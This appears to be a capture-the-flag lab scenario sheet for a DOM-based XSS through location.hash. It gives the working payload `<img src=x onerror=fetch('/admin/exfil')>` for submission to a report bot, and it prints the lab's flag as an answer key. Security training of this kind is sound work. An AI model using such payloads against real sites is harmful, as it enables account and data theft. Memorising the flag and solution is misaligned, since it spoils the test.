# Scenario 020 — DOM-based XSS via location.hash

**Port:** 8020 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** XSS-DOM

Submit `/#<img src=x onerror=fetch('/admin/exfil')>` to /report.
The bot's emulator processes `<script>` tags including the inline reflector.

## Flag
`FLAG{d79a5613887c4dd8598621c92cc97e0b}`
